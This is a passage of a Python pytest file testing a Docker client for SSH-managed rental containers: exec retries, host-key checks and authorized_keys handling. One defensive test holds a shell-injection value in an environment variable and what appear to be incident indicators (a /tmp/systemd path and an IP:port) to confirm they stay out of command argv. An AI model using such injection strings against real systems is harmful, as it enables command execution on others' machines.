        command=api_client.created_container["command"],
        ports=api_client.created_container["ports"],
    )

    assert container_config["ExposedPorts"] == {
        "22/tcp": {},
        "40000/tcp": {},
    }
    assert api_client.host_config_kwargs["port_bindings"] == {
        "22/tcp": 30022,
        "40000/tcp": 30040,
    }


@pytest.mark.asyncio
async def test_exec_in_container_passes_argv_and_environment_as_data():
    api_client = FakeApiClient()
    client = RentalDockerSdkClient(api_client)

    result = await client.exec_in_container(
        ContainerExecSpec(
            container_name="pod_exec",
            argv=("sh", "-c", "cat /tmp/file"),
            environment={"A": "B"},
        )
    )

    assert result.exit_status == 0
    assert result.stdout == "stdout"
    assert result.stderr == "stderr"
    assert api_client.exec_created == [
        {
            "container": "pod_exec",
            "cmd": ["sh", "-c", "cat /tmp/file"],
            "stdin": False,
            "environment": {"A": "B"},
            # DAH-2534: pinned so a non-root image USER cannot break /root writes.
            "user": "0",
        }
    ]
    assert api_client.exec_started == [("exec-id", {"demux": True})]
    assert api_client.containers_inspected == ["pod_exec"]


@pytest.mark.asyncio
async def test_exec_in_container_with_stdin_demuxes_socket_stdout_and_stderr():
    api_client = SocketExecApiClient()
    client = RentalDockerSdkClient(api_client)

    result = await client.exec_in_container(
        ContainerExecSpec(
            container_name="pod_exec",
            argv=("sh", "-c", "cat > /tmp/file"),
            stdin="stdin payload\n",
        )
    )
    api_client.server_thread.join(timeout=1)

    assert api_client.server_thread.is_alive() is False
    assert api_client.stdin_received == b"stdin payload\n"
    assert result.exit_status == 0
    assert result.stdout == "socket-stdout"
    assert result.stderr == "socket-stderr"
    assert api_client.exec_created == [
        {
            "container": "pod_exec",
            "cmd": ["sh", "-c", "cat > /tmp/file"],
            "stdin": True,
            "environment": None,
            "user": "0",
        }
    ]
    assert api_client.exec_started == [("exec-id", {"socket": True})]
    assert api_client.containers_inspected == ["pod_exec"]


@pytest.mark.asyncio
async def test_exec_in_container_waits_for_container_ready_before_first_exec(monkeypatch):
    monkeypatch.setattr(rental_docker_sdk, "_DOCKER_EXEC_READY_POLL_INTERVAL_SECONDS", 0)
    api_client = FakeApiClient()
    api_client.container_states = [
        _container_state(status="restarting", running=True, restarting=True),
        _container_state(status="restarting", running=True, restarting=True),
        _container_state(),
    ]
    client = RentalDockerSdkClient(api_client)

    result = await client.exec_in_container(
        ContainerExecSpec(
            container_name="pod_exec",
            argv=("sh", "-c", "cat /tmp/file"),
        )
    )

    assert result.exit_status == 0
    assert result.stdout == "stdout"
    assert api_client.events == [
        "inspect_container",
        "inspect_container",
        "inspect_container",
        "exec_create",
    ]
    assert len(api_client.exec_created) == 1


@pytest.mark.asyncio
async def test_exec_in_container_fails_without_exec_when_container_exited():
    api_client = FakeApiClient()
    api_client.container_states = [
        _container_state(
            status="exited",
            running=False,
            exit_code=42,
            error="startup command failed",
        )
    ]
    client = RentalDockerSdkClient(api_client)

    with pytest.raises(
        RentalDockerOperationError,
        match="status='exited'.*exit_code=42.*startup command failed",
    ):
        await client.exec_in_container(
            ContainerExecSpec(
                container_name="pod_exec",
                argv=("sh", "-c", "cat /tmp/file"),
            )
        )

    assert api_client.exec_created == []
    assert api_client.events == ["inspect_container"]


@pytest.mark.asyncio
async def test_exec_in_container_fails_without_exec_when_container_never_ready(monkeypatch):
    monkeypatch.setattr(rental_docker_sdk, "_DOCKER_EXEC_READY_TIMEOUT_SECONDS", 0)
    api_client = FakeApiClient()
    api_client.container_states = [
        _container_state(status="restarting", running=True, restarting=True)
    ]
    client = RentalDockerSdkClient(api_client)

    with pytest.raises(
        RentalDockerOperationError,
        match="did not become ready for exec",
    ):
        await client.exec_in_container(
            ContainerExecSpec(
                container_name="pod_exec",
                argv=("sh", "-c", "cat /tmp/file"),
            )
        )

    assert api_client.exec_created == []
    assert api_client.events == ["inspect_container"]


@pytest.mark.asyncio
async def test_exec_in_container_retries_transient_container_restarting_on_exec_create(monkeypatch):
    monkeypatch.setattr(
        rental_docker_sdk,
        "_DOCKER_EXEC_TRANSIENT_RETRY_DELAYS_SECONDS",
        (0,),
    )
    api_client = RestartingExecCreateApiClient()
    client = RentalDockerSdkClient(api_client)

    result = await client.exec_in_container(
        ContainerExecSpec(
            container_name="pod_exec",
            argv=("sh", "-c", "cat /tmp/file"),
        )
    )

    assert result.exit_status == 0
    assert result.stdout == "stdout"
    assert len(api_client.exec_created) == 2
    assert api_client.exec_started == [("exec-id", {"demux": True})]
    assert api_client.containers_inspected == ["pod_exec", "pod_exec"]


@pytest.mark.asyncio
async def test_exec_in_container_rechecks_readiness_before_retry(monkeypatch):
    monkeypatch.setattr(
        rental_docker_sdk,
        "_DOCKER_EXEC_TRANSIENT_RETRY_DELAYS_SECONDS",
        (0,),
    )
    api_client = RestartingExecCreateApiClient()
    client = RentalDockerSdkClient(api_client)

    result = await client.exec_in_container(
        ContainerExecSpec(
            container_name="pod_exec",
            argv=("sh", "-c", "cat /tmp/file"),
        )
    )

    assert result.exit_status == 0
    assert api_client.containers_inspected == ["pod_exec", "pod_exec"]
    assert len(api_client.exec_created) == 2


@pytest.mark.asyncio
async def test_exec_in_container_retries_transient_container_restarting_on_exec_start(monkeypatch):
    monkeypatch.setattr(
        rental_docker_sdk,
        "_DOCKER_EXEC_TRANSIENT_RETRY_DELAYS_SECONDS",
        (0,),
    )
    api_client = RestartingExecStartApiClient()
    client = RentalDockerSdkClient(api_client)

    result = await client.exec_in_container(
        ContainerExecSpec(
            container_name="pod_exec",
            argv=("sh", "-c", "cat /tmp/file"),
        )
    )

    assert result.exit_status == 0
    assert result.stdout == "stdout"
    assert len(api_client.exec_created) == 2
    assert api_client.exec_started == [
        ("exec-id-1", {"demux": True}),
        ("exec-id-2", {"demux": True}),
    ]
    assert api_client.containers_inspected == ["pod_exec", "pod_exec"]


@pytest.mark.asyncio
async def test_exec_in_container_keeps_original_restart_conflict_after_retry_budget(monkeypatch):
    monkeypatch.setattr(
        rental_docker_sdk,
        "_DOCKER_EXEC_TRANSIENT_RETRY_DELAYS_SECONDS",
        (0, 0),
    )
    api_client = RestartingExecCreateApiClient()
    api_client.remaining_restarts = 10
    client = RentalDockerSdkClient(api_client)

    # DAH-3593: the message names the container state; Docker's 409 text rides as the cause
    with pytest.raises(RentalDockerOperationError, match="^container restarting, exit_code=") as raised:
        await client.exec_in_container(
            ContainerExecSpec(
                container_name="pod_exec",
                argv=("sh", "-c", "cat /tmp/file"),
            )
        )

    assert "Container abc123 is restarting, wait until the container is running" in str(
        raised.value.__cause__
    )
    # and in the message itself: the backend's IMAGE_EXITED_MARKERS match `is restarting` there
    assert "Container abc123 is restarting" in str(raised.value)
    assert len(api_client.exec_created) == 3
    assert api_client.exec_started == []
    # three readiness inspects, then one more to read the exit code for the message
    assert api_client.containers_inspected == ["pod_exec", "pod_exec", "pod_exec", "pod_exec"]


@pytest.mark.asyncio
async def test_exec_in_container_does_not_retry_other_conflicts(monkeypatch):
    monkeypatch.setattr(
        rental_docker_sdk,
        "_DOCKER_EXEC_TRANSIENT_RETRY_DELAYS_SECONDS",
        (0, 0),
    )
    api_client = OtherConflictExecCreateApiClient()
    client = RentalDockerSdkClient(api_client)

    with pytest.raises(
        RentalDockerOperationError,
        match="container name is already in use",
    ):
        await client.exec_in_container(
            ContainerExecSpec(
                container_name="pod_exec",
                argv=("sh", "-c", "cat /tmp/file"),
            )
        )

    assert len(api_client.exec_created) == 1
    assert api_client.containers_inspected == ["pod_exec"]


@pytest.mark.parametrize(
    "transient_stdout",
    [
        SETNS_OCI_EXEC_ERROR,
        CGROUP_OCI_EXEC_ERROR,
    ],
)
@pytest.mark.asyncio
async def test_exec_in_container_retries_transient_oci_exec_result(
    monkeypatch,
    transient_stdout,
):
    monkeypatch.setattr(
        rental_docker_sdk,
        "_DOCKER_EXEC_TRANSIENT_RETRY_DELAYS_SECONDS",
        (0,),
    )
    api_client = ExecResultApiClient(
        failing_stdout=transient_stdout,
        failing_exit_status=128,
    )
    client = RentalDockerSdkClient(api_client)

    result = await client.exec_in_container(
        ContainerExecSpec(
            container_name="pod_exec",
            argv=("sh", "-c", "cat /tmp/file"),
        )
    )

    assert result.exit_status == 0
    assert result.stdout == "stdout"
    assert len(api_client.exec_created) == 2
    assert api_client.exec_started == [
        ("exec-id-1", {"demux": True}),
        ("exec-id-2", {"demux": True}),
    ]
    assert api_client.containers_inspected == ["pod_exec", "pod_exec"]


@pytest.mark.asyncio
async def test_exec_in_container_returns_transient_oci_result_after_retry_budget(monkeypatch):
    monkeypatch.setattr(
        rental_docker_sdk,
        "_DOCKER_EXEC_TRANSIENT_RETRY_DELAYS_SECONDS",
        (0, 0),
    )
    api_client = ExecResultApiClient(
        failing_stdout=SETNS_OCI_EXEC_ERROR,
        failing_exit_status=128,
        remaining_failures=10,
    )
    client = RentalDockerSdkClient(api_client)

    result = await client.exec_in_container(
        ContainerExecSpec(
            container_name="pod_exec",
            argv=("sh", "-c", "cat /tmp/file"),
        )
    )

    assert result.exit_status == 128
    assert result.stdout == SETNS_OCI_EXEC_ERROR
    assert len(api_client.exec_created) == 3
    assert api_client.containers_inspected == ["pod_exec", "pod_exec", "pod_exec"]


@pytest.mark.asyncio
async def test_exec_in_container_does_not_retry_non_transient_oci_result(monkeypatch):
    monkeypatch.setattr(
        rental_docker_sdk,
        "_DOCKER_EXEC_TRANSIENT_RETRY_DELAYS_SECONDS",
        (0, 0),
    )
    api_client = ExecResultApiClient(
        failing_stdout='OCI runtime exec failed: exec: "missing": executable file not found\r\n',
        failing_exit_status=127,
        remaining_failures=1,
    )
    client = RentalDockerSdkClient(api_client)

    result = await client.exec_in_container(
        ContainerExecSpec(
            container_name="pod_exec",
            argv=("missing",),
        )
    )

    assert result.exit_status == 127
    assert len(api_client.exec_created) == 1
    assert api_client.containers_inspected == ["pod_exec"]


def test_stdin_exec_spec_builders_keep_values_out_of_argv():
    public_key = INCIDENT_PUBLIC_KEY
    key_spec = build_authorized_keys_exec_spec(
        container_name="pod_key",
        public_keys=[public_key],
    )
    remove_key_spec = build_remove_authorized_keys_exec_spec(
        container_name="pod_key",
        public_keys=[public_key],
    )
    env_spec = build_environment_exec_spec(
        container_name="pod_env",
        environment={
            "HOSTILE_ENV": "value'; echo ENV_MARKER; $(echo env)",
            "MULTILINE_ENV": "line1\nENV_NEWLINE_MARKER",
        },
    )

    assert key_spec is not None
    assert public_key not in " ".join(key_spec.argv)
    assert key_spec.stdin == f"{public_key}\n"
    assert remove_key_spec is not None
    assert public_key not in " ".join(remove_key_spec.argv)
    assert remove_key_spec.stdin == f"{public_key}\n"
    assert "grep -vxF -f" in " ".join(remove_key_spec.argv)
    assert "/tmp/systemd" not in " ".join(remove_key_spec.argv)
    assert "203.23.128.30:443/linux_wss" not in " ".join(remove_key_spec.argv)
    assert env_spec is not None
    assert "ENV_MARKER" not in " ".join(env_spec.argv)
    assert "ENV_NEWLINE_MARKER" not in " ".join(env_spec.argv)
    assert "HOSTILE_ENV=value'; echo ENV_MARKER; $(echo env)\n" in env_spec.stdin
    assert "MULTILINE_ENV=line1\nENV_NEWLINE_MARKER\n" in env_spec.stdin


@pytest.mark.asyncio
async def test_a_start_waits_for_docker_as_long_as_it_is_told():
    api_client = FakeApiClient()
    seen = []
    api_client.start = lambda container: seen.append((container, api_client.timeout))

    client = RentalDockerSdkClient(api_client)
    await client.start(container_name="pod", timeout=1800)
    await client.start(container_name="pod")

    assert seen == [("pod", 1800), ("pod", 60)]


@pytest.mark.asyncio
async def test_delete_helpers_call_sdk_volume_apis():
    api_client = FakeApiClient()
    client = RentalDockerSdkClient(api_client)

    await client.create_volume(
        volume_name="volume_test",
        driver="vloopback",
        driver_opts={"size": "23g"},
        timeout=133,
        labels=FILLER_VOLUME_LABELS,
    )
    await client.remove_volume(volume_name="volume_test", force=True)

    assert api_client.created_volumes == [
        {
            "name": "volume_test",
            "driver": "vloopback",
            "driver_opts": {"size": "23g"},
            "labels": FILLER_VOLUME_LABELS,
            "client_timeout": 133,
        }
    ]
    assert api_client.timeout == 60
    assert api_client.removed_volumes == [("volume_test", {"force": True})]


@pytest.mark.asyncio
@pytest.mark.parametrize(
    ("repo_tags", "expect_removed"),
    [
        ([], True),
        (["python@sha256:abc"], True),
        (["daturaai/pytorch:latest"], False),
        (["python@sha256:abc", "python:3"], False),
    ],
)
async def test_an_image_is_removed_by_id_only_once_no_tag_names_it(repo_tags, expect_removed):
    api_client = FakeApiClient()
    api_client.repo_tags = repo_tags

    assert await RentalDockerSdkClient(api_client).remove_image_if_untagged(image_id="sha256:pod") is expect_removed
    assert api_client.removed_images == (["sha256:pod"] if expect_removed else [])


@pytest.mark.asyncio
async def test_container_image_gives_the_id_and_the_name_the_container_was_created_with():
    api_client = FakeApiClient()
    api_client.container_states = [{"Image": "sha256:pod", "Config": {"Image": "ghcr.io/org/app@sha256:abc"}}]
    client = RentalDockerSdkClient(api_client)

    assert await client.container_image(container="pod") == ("sha256:pod", "ghcr.io/org/app@sha256:abc")
    assert await client.container_image_id(container="pod") == "sha256:pod"


@pytest.mark.asyncio
async def test_factory_does_not_mutate_home_and_closes_client(monkeypatch):
    original_home = "/validator/home"
    monkeypatch.setenv("HOME", original_home)
    created = {}
    api_client = FakeApiClient()

    def api_client_factory(**kwargs):
        created["kwargs"] = kwargs
        created["observed_home"] = os.environ.get("HOME")
        return api_client

    def validate_known_hosts(known_hosts_path):
        created["key_mode"] = (
            known_hosts_path.parent / "id_executor"
        ).stat().st_mode & 0o777
        created["known_hosts"] = known_hosts_path.read_text()

    monkeypatch.setattr(
        "services.rental_docker_sdk._validate_paramiko_known_hosts",
        validate_known_hosts,
    )
    factory = RentalDockerSdkClientFactory(api_client_factory=api_client_factory)
    executor_info = ExecutorSSHInfo(
        uuid="executor-id",
        address="127.0.0.1",
        port=8000,
        ssh_username="root",
        ssh_port=2222,
        python_path="/usr/bin/python",
        root_dir="/root",
        ssh_host_key="ssh-ed25519 AAAATESTKEY",
    )

    async with factory.connect(
        executor_info=executor_info,
        private_key="PRIVATE KEY",
    ) as client:
        assert isinstance(client, RentalDockerSdkClient)

    assert created["kwargs"]["base_url"] == "ssh://root@127.0.0.1:2222"
    assert created["kwargs"]["use_ssh_client"] is False
    assert "PRIVATE KEY" not in str(created["kwargs"])
    assert created["observed_home"] == original_home
    assert created["key_mode"] == 0o600
    assert "[127.0.0.1]:2222 ssh-ed25519 AAAATESTKEY" in created["known_hosts"]
    assert os.environ.get("HOME") == original_home
    assert api_client.closed is True


@pytest.mark.asyncio
async def test_factory_fails_closed_without_executor_host_key():
    api_client_factory = Mock()
    factory = RentalDockerSdkClientFactory(api_client_factory=api_client_factory)
    executor_info = ExecutorSSHInfo(
        uuid="executor-id",
        address="127.0.0.1",
        port=8000,
        ssh_username="root",
        ssh_port=2222,
        python_path="/usr/bin/python",
        root_dir="/root",
        ssh_host_key=None,
    )

    with pytest.raises(RentalDockerConnectionError):
        async with factory.connect(
            executor_info=executor_info,
            private_key="PRIVATE KEY",
        ):
            pass

    api_client_factory.assert_not_called()


def test_require_rental_docker_ssh_host_key_rejects_blank_key():
    executor_info = ExecutorSSHInfo(
        uuid="executor-id",
        address="127.0.0.1",
        port=8000,
        ssh_username="root",
        ssh_port=2222,
        python_path="/usr/bin/python",
        root_dir="/root",
        ssh_host_key="   ",
    )

    with pytest.raises(RentalDockerConnectionError, match="missing ssh_host_key"):
        require_rental_docker_ssh_host_key(executor_info)


def test_require_rental_docker_ssh_host_key_strips_present_key():
    executor_info = ExecutorSSHInfo(
        uuid="executor-id",
        address="127.0.0.1",
        port=8000,
        ssh_username="root",
        ssh_port=2222,
        python_path="/usr/bin/python",
        root_dir="/root",
        ssh_host_key="  ssh-ed25519 AAAATESTKEY  ",
    )

    assert require_rental_docker_ssh_host_key(executor_info) == "ssh-ed25519 AAAATESTKEY"


@pytest.mark.parametrize(
    ("reported", "registered", "accepted"),
    [
        ("ssh-ed25519 AAAATESTKEY", "ssh-ed25519 AAAAOTHERKEY", False),
        ("ssh-ed25519 AAAATESTKEY", "ssh-ed25519 AAAAOTHERKEY\nssh-ed25519 AAAATESTKEY node", True),
        ("ssh-ed25519 AAAATESTKEY\nssh-ed25519 AAAAOTHERKEY", "ssh-ed25519 AAAATESTKEY", False),
    ],
)
def test_require_rental_docker_ssh_host_key_checks_a_hostnames_registered_key(reported, registered, accepted):
    # the model refuses a multi-line reported key from a node; the check refuses it all the same
    executor_info = ExecutorSSHInfo.model_construct(
        uuid="executor-id",
        address="node.example",
        port=8000,
        ssh_username="root",
        ssh_port=2222,
        python_path="/usr/bin/python",
        root_dir="/root",
        ssh_host_key=reported,
        expected_ssh_host_key=registered,
    )

    if accepted:
        assert require_rental_docker_ssh_host_key(executor_info) == reported
    else:
        with pytest.raises(RentalDockerConnectionError, match="not the host key registered"):
            require_rental_docker_ssh_host_key(executor_info)


def test_rental_ssh_adapter_uses_explicit_key_and_known_hosts(monkeypatch, tmp_path):
    import paramiko

    key_path = tmp_path / "id_executor"
    known_hosts_path = tmp_path / "known_hosts"
    key_path.write_text("PRIVATE KEY")
    known_hosts_path.write_text("[127.0.0.1]:2222 ssh-ed25519 AAAATESTKEY\n")
    calls = {}

    class FakeSSHClient:
        def load_host_keys(self, path):
            calls["host_keys_path"] = path

        def load_system_host_keys(self):
            raise AssertionError("system host keys should not be loaded")

        def set_missing_host_key_policy(self, policy):
            calls["policy"] = policy

    class FakeRejectPolicy:
        pass

    monkeypatch.setattr(paramiko, "SSHClient", FakeSSHClient)
    monkeypatch.setattr(paramiko, "RejectPolicy", FakeRejectPolicy)

    adapter_class = _build_rental_ssh_http_adapter_class(
        key_path=key_path,
        known_hosts_path=known_hosts_path,
    )
    adapter = adapter_class.__new__(adapter_class)

    adapter._create_paramiko_client("ssh://root@127.0.0.1:2222")

    assert adapter.ssh_params == {
        "hostname": "127.0.0.1",
        "port": 2222,
        "username": "root",
        "key_filename": str(key_path),
        "look_for_keys": False,
        "allow_agent": False,
        # a (re)connect is bounded: TCP connect, banner, key auth
        "timeout": 15,
        "banner_timeout": 15,
        "auth_timeout": 15,
    }
    assert calls["host_keys_path"] == str(known_hosts_path)
    assert isinstance(calls["policy"], FakeRejectPolicy)


# DAH-3678: one read of the container's state after a failed exec, for the create path to tell an
# image whose CMD exits at once (DAH-2624) from an exec that failed inside a running container.


@pytest.mark.asyncio
async def test_inspect_container_state_reads_state_and_restart_count():
    api_client = FakeApiClient()
    api_client.container_states = [
        {**_container_state(status="exited", running=False, exit_code=0), "RestartCount": 3},
    ]
    client = RentalDockerSdkClient(api_client)

    state = await client.inspect_container_state(container_name="pod_exec")

    assert api_client.containers_inspected == ["pod_exec"]
    assert (state.status, state.running, state.restarting) == ("exited", False, False)
    assert (state.exit_code, state.restart_count, state.error) == (0, 3, None)
    assert state.exited_since_start is True
    assert "status='exited'" in state.describe() and "restart_count=3" in state.describe()


@pytest.mark.parametrize(
    "oom_killed,exit_code,expected_killed_by_host",
    [
        pytest.param(True, 137, True, id="oom-killed"),
        pytest.param(False, 137, True, id="sigkill"),
        pytest.param(False, 1, False, id="own-exit"),
    ],
)
@pytest.mark.asyncio
async def test_inspect_container_state_tells_a_host_kill(oom_killed, exit_code, expected_killed_by_host):
    inspect_result = _container_state(status="exited", running=False, exit_code=exit_code)
    inspect_result["State"]["OOMKilled"] = oom_killed
    api_client = FakeApiClient()
    api_client.container_states = [inspect_result]
    client = RentalDockerSdkClient(api_client)

    state = await client.inspect_container_state(container_name="pod_exec")

    assert state.oom_killed is oom_killed
    assert state.killed_by_host is expected_killed_by_host


@pytest.mark.parametrize(
    "inspect_result,expected_exited_since_start",
    [
        pytest.param(_container_state(), False, id="running-never-restarted"),
        pytest.param({**_container_state(), "RestartCount": 1}, True, id="running-again-after-a-restart"),
        pytest.param(
            _container_state(status="restarting", running=True, restarting=True), True, id="restarting"
        ),
        pytest.param(_container_state(status="exited", running=False, exit_code=1), True, id="exited"),
        pytest.param(_container_state(status="dead", running=False, dead=True), True, id="dead"),
        pytest.param(_container_state(status="created", running=False), False, id="never-started"),
        pytest.param(_container_state(status="paused", running=True, paused=True), False, id="paused"),
    ],
)
@pytest.mark.asyncio
async def test_inspect_container_state_tells_an_exit_since_start(inspect_result, expected_exited_since_start):
    api_client = FakeApiClient()
    api_client.container_states = [inspect_result]
    client = RentalDockerSdkClient(api_client)

    state = await client.inspect_container_state(container_name="pod_exec")

    assert state.exited_since_start is expected_exited_since_start


@pytest.mark.asyncio
async def test_inspect_container_state_wraps_the_daemon_error():
    api_client = FakeApiClient()
    api_client.inspect_container = Mock(side_effect=NotFound("No such container: pod_exec"))
    client = RentalDockerSdkClient(api_client)

    with pytest.raises(RentalDockerOperationError, match="inspect container failed.*No such container"):
        await client.inspect_container_state(container_name="pod_exec")


@pytest.mark.asyncio
async def test_inspect_container_state_without_a_state_block_is_an_error():
    api_client = FakeApiClient()
    api_client.container_states = [{"Id": "container-id"}]
    client = RentalDockerSdkClient(api_client)

    with pytest.raises(RentalDockerOperationError, match="did not include container State"):
        await client.inspect_container_state(container_name="pod_exec")


def test_rental_ssh_adapter_sets_a_keepalive_on_its_transport(monkeypatch, tmp_path):
    """The SDK's paramiko session idles through a long build, so the adapter arms its keepalive
    right after every connect."""
    import paramiko

    key_path = tmp_path / "id_executor"
    known_hosts_path = tmp_path / "known_hosts"
    key_path.write_text("PRIVATE KEY")
    known_hosts_path.write_text("[127.0.0.1]:2222 ssh-ed25519 AAAATESTKEY\n")
    keepalives = []

    class FakeTransport:
        def set_keepalive(self, interval):
            keepalives.append(interval)

    class FakeSSHClient:
        def __init__(self):
            self.connected_with = None
            self._transport = None

        def load_host_keys(self, path):
            pass

        def set_missing_host_key_policy(self, policy):
            pass

        def connect(self, **params):
            self.connected_with = params
            self._transport = FakeTransport()

        def get_transport(self):
            return self._transport

    monkeypatch.setattr(paramiko, "SSHClient", FakeSSHClient)

    adapter_class = _build_rental_ssh_http_adapter_class(
        key_path=key_path,
        known_hosts_path=known_hosts_path,
    )
    # Through docker-py's own constructor: SSHHTTPAdapter.__init__ is what calls _connect, so the
    # hook the fix relies on is pinned here, not assumed. The adapter defers that connect until the
    # builder has released the adapter-swap lock.
    adapter = adapter_class("ssh://root@127.0.0.1:2222")
    assert adapter.ssh_client.connected_with is None
    assert keepalives == []

    adapter.connect_deferred()

    assert adapter.ssh_client.connected_with["hostname"] == "127.0.0.1"
    assert keepalives == [RENTAL_DOCKER_SSH_KEEPALIVE_INTERVAL_SEC]
    assert 0 < RENTAL_DOCKER_SSH_KEEPALIVE_INTERVAL_SEC <= 60

    # docker-py reconnects a closed transport through the same hook.
    adapter._connect()
    assert keepalives == [RENTAL_DOCKER_SSH_KEEPALIVE_INTERVAL_SEC] * 2


def test_rental_ssh_adapter_connect_without_transport_does_not_fail(monkeypatch, tmp_path):
    """A connect that leaves no transport (a stub client, or docker-py's shell-out mode) must not
    turn into an AttributeError of our own."""
    import paramiko

    key_path = tmp_path / "id_executor"
    known_hosts_path = tmp_path / "known_hosts"
    key_path.write_text("PRIVATE KEY")
    known_hosts_path.write_text("[127.0.0.1]:2222 ssh-ed25519 AAAATESTKEY\n")

    class FakeSSHClient:
        def load_host_keys(self, path):
            pass

        def set_missing_host_key_policy(self, policy):
            pass

        def connect(self, **params):
            pass

        def get_transport(self):
            return None

    monkeypatch.setattr(paramiko, "SSHClient", FakeSSHClient)

    adapter_class = _build_rental_ssh_http_adapter_class(
        key_path=key_path,
        known_hosts_path=known_hosts_path,
    )
    adapter = adapter_class.__new__(adapter_class)
    adapter._create_paramiko_client("ssh://root@127.0.0.1:2222")

    adapter._connect()


# DAH-3467: container_status is what the delete path asks after a remove read timeout. A 404 is the
# only answer that may report the container gone; every other failure has to surface as an error.
@pytest.mark.asyncio
async def test_container_status_returns_none_when_dockerd_no_longer_knows_the_name():
    api_client = FakeApiClient()
    api_client.inspect_container_error = NotFound(
        '404 Client Error for http+docker://ssh/v1.52/containers/pod_gone/json: '
        'Not Found ("No such container: pod_gone")'
    )
    client = RentalDockerSdkClient(api_client)

    assert await client.container_status(container_name="pod_gone") is None
    assert api_client.containers_inspected == ["pod_gone"]


@pytest.mark.asyncio
async def test_container_status_returns_the_lowercased_state_status():
    api_client = FakeApiClient()
    api_client.container_states = [_container_state(status="Removing", running=False)]
    client = RentalDockerSdkClient(api_client)

    assert await client.container_status(container_name="pod_slow") == "removing"


@pytest.mark.asyncio
async def test_container_status_raises_on_any_other_inspect_failure():
    api_client = FakeApiClient()
    api_client.inspect_container_error = APIError("500 Server Error: daemon exploded")
    client = RentalDockerSdkClient(api_client)

    with pytest.raises(RentalDockerOperationError, match="inspect container failed.*daemon exploded"):
        await client.container_status(container_name="pod_slow")


def _executor_info_named(address: str) -> ExecutorSSHInfo:
    return ExecutorSSHInfo(
        uuid="executor-id",
        address=address,
        port=8000,
        ssh_username="root",
        ssh_port=2222,
        python_path="/usr/bin/python",
        root_dir="/root",
        ssh_host_key="ssh-ed25519 AAAATESTKEY",
    )


@pytest.mark.asyncio
async def test_factory_refuses_a_hostname_with_a_private_address_before_building_a_client(monkeypatch):
    # Arrange
    # the rental connect resolves in node_host's pool (socket.getaddrinfo), not via loop.getaddrinfo
    def private(host, port, **kwargs):
        return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("10.0.0.5", port))]

    monkeypatch.setattr(socket, "getaddrinfo", private)
    api_client_factory = Mock()
    factory = RentalDockerSdkClientFactory(api_client_factory=api_client_factory)

    # Act / Assert
    with pytest.raises(RentalDockerConnectionError, match="non-public"):
        async with factory.connect(
            executor_info=_executor_info_named("gpu-node1.example.net"),
            private_key="PRIVATE KEY",
        ):
            pass
    api_client_factory.assert_not_called()


def test_rental_ssh_adapter_hands_paramiko_a_socket_to_the_pinned_address(tmp_path):
    # Arrange
    listener = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    listener.bind(("127.0.0.1", 0))
    listener.listen(1)
    port = listener.getsockname()[1]
    pinned = [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("127.0.0.1", port))]
    connected = {}

    class FakeSSHClient:
        def connect(self, **params):
            connected.update(params)

        def get_transport(self):
            return None

    adapter_class = _build_rental_ssh_http_adapter_class(
        key_path=tmp_path / "id_executor",
        known_hosts_path=tmp_path / "known_hosts",
        pinned_addresses=pinned,
    )
    adapter = adapter_class.__new__(adapter_class)
    adapter.ssh_client = FakeSSHClient()
    adapter.ssh_params = {"hostname": "gpu-node1.example.net", "port": port}

    # Act
    adapter._connect()

    # Assert: the name stays the hostname (known_hosts); the socket is to the pinned address
    try:
        assert connected["hostname"] == "gpu-node1.example.net"
        assert connected["sock"].getpeername() == ("127.0.0.1", port)
    finally:
        connected["sock"].close()
        listener.close()


@pytest.mark.asyncio
async def test_container_identity_is_id_and_start_time_and_none_once_the_container_is_gone():
    api_client = Mock()
    api_client.inspect_container = Mock(return_value={"Id": "cid", "State": {"StartedAt": "t1"}})
    client = RentalDockerSdkClient(api_client)

    assert await client.container_identity(container_name="pod_x") == "cid@t1"

    api_client.inspect_container = Mock(side_effect=NotFound("gone"))
    assert await client.container_identity(container_name="pod_x") is None


def _run_key_append(spec, env=None) -> subprocess.CompletedProcess:
    return subprocess.run(list(spec.argv), input=spec.stdin, capture_output=True, text=True, env=env)


def test_authorized_keys_append_adds_the_keys_within_the_deadline(tmp_path):
    target = tmp_path / "ssh" / "authorized_keys"
    target.parent.mkdir()
    target.write_text("existing\n")

    completed = _run_key_append(
        build_authorized_keys_exec_spec(container_name="pod_key", public_keys=["k1", "k2"], target_path=str(target))
    )

    assert completed.returncode == 0, completed.stderr
    assert target.read_text() == "existing\nk1\nk2\n"


def test_authorized_keys_append_past_its_deadline_appends_nothing(tmp_path):
    # DAH-6441: a stalled add must never append after the backend confirmed a removal
    target = tmp_path / "ssh" / "authorized_keys"
    target.parent.mkdir()
    target.write_text("existing\n")

    completed = _run_key_append(
        build_authorized_keys_exec_spec(
            container_name="pod_key", public_keys=["k1"], target_path=str(target), append_deadline_seconds=-1
        )
    )

    assert completed.returncode == 75
    assert target.read_text() == "existing\n"


def test_authorized_keys_append_that_cannot_read_its_keys_appends_nothing(tmp_path):
    blocker = tmp_path / "ssh"
    blocker.write_text("a file where the directory should be")

    completed = _run_key_append(
        build_authorized_keys_exec_spec(
            container_name="pod_key", public_keys=["k1"], target_path=str(blocker / "authorized_keys")
        )
    )

    assert completed.returncode == 1
    assert blocker.read_text() == "a file where the directory should be"


def test_authorized_keys_append_needs_no_date_or_mktemp_in_the_image(tmp_path):
    # minimal rental images: only the tools the add always used (sh, cat, mkdir, chmod) are on PATH
    tools = tmp_path / "bin"
    tools.mkdir()
    for tool in ("sh", "cat", "mkdir", "chmod"):
        (tools / tool).symlink_to(shutil.which(tool))
    target = tmp_path / "ssh" / "authorized_keys"
    spec = build_authorized_keys_exec_spec(container_name="pod_key", public_keys=["k1", "k2"], target_path=str(target))

    completed = subprocess.run(
        [str(tools / "sh"), *spec.argv[1:]], input=spec.stdin, capture_output=True, text=True, env={"PATH": str(tools)}
    )

    assert completed.returncode == 0, completed.stderr
    assert target.read_text() == "k1\nk2\n"
    assert "date" not in spec.argv[2] and "mktemp" not in spec.argv[2]


def test_authorized_keys_append_reads_the_clock_whole_as_sysboxfs_needs(tmp_path):
    # DAH-6441: in a Sysbox pod /proc/uptime fails the shell's byte-wise `read` (rc 1, empty) but a whole read works;
    # a `read` that always fails stands in for it, so the clock must come from cat alone
    target = tmp_path / "ssh" / "authorized_keys"
    spec = build_authorized_keys_exec_spec(container_name="pod_key", public_keys=["k1"], target_path=str(target))

    completed = subprocess.run(
        ["sh", "-c", "read() { return 1; }; " + spec.argv[2]], input=spec.stdin, capture_output=True, text=True
    )

    assert completed.returncode == 0, completed.stderr
